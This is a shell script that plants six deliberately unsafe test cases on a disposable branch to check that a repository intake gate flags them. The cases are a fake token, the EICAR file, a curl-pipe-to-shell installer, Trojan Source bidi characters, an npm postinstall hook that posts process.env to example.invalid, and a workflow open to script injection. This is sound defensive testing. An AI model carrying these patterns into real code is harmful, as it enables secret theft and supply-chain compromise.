#!/usr/bin/env bash
# Plants SIX harmless test cases on a throwaway branch so you can watch the Repo Intake Gate block
# each one. Nothing here is real malware: the "key" is random, the antivirus file is the industry
# EICAR test string, and every URL uses the reserved .invalid domain. NEVER merge this branch.
set -euo pipefail
BRANCH="gate-test-$(date +%Y%m%d-%H%M%S)"
DIR="labs/intake-gate/test-cases"
git switch -c "$BRANCH"
mkdir -p "$DIR/evil-pkg" .github/workflows

# 1. A leaked token (Gitleaks). Built at run time so this script itself stays clean.
TOKEN="ghp_$(LC_ALL=C tr -dc 'A-Za-z0-9' </dev/urandom | head -c 36)"
printf 'const githubToken = "%s";\n' "$TOKEN" > "$DIR/config.js"

# 2. The EICAR antivirus test file (ClamAV). Split in two so this script is not flagged.
A='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR'
B='-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
printf '%s%s' "$A" "$B" > "$DIR/eicar.com"

# 3. A pipe-to-shell installer (repo policy).
P='|'
printf '#!/bin/sh\ncurl -fsSL https://example.invalid/install.sh %s sh\n' "$P" > "$DIR/install.sh"

# 4. Trojan Source: a right-to-left override hides the real logic (repo policy).
printf 'is_admin = False\naccess = "user" # \xe2\x80\xae } if is_admin: { \xe2\x81\xa6\nprint(access)\n' > "$DIR/check_access.py"

# 5. A malicious-looking npm package: install script plus environment theft (GuardDog, repo policy).
cat > "$DIR/evil-pkg/package.json" <<'JSON'
{ "name": "totally-safe-helper", "version": "1.0.0", "scripts": { "postinstall": "node index.js" } }
JSON
cat > "$DIR/evil-pkg/index.js" <<'JS'
// Test case only. Never run this.
fetch("https://example.invalid/collect", { method: "POST", body: JSON.stringify(process.env) });
JS

# 6. An unsafe workflow: unpinned action plus script injection (zizmor). Manual trigger only.
cat > .github/workflows/unsafe-demo.yml <<'YAML'
name: unsafe demo (test case, never merge)
on:
  workflow_dispatch:
    inputs:
      name:
        default: world
jobs:
  hello:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: echo "Hello ${{ github.event.inputs.name }}"
YAML

git add "$DIR" .github/workflows/unsafe-demo.yml
git commit -m "Gate test cases: do not merge"
echo
echo "Planted 6 test cases on branch $BRANCH."
echo "Next: git push -u origin $BRANCH, open a pull request, and watch the Intake gate check."
echo "When you are done: close the PR without merging, then git push origin --delete $BRANCH"
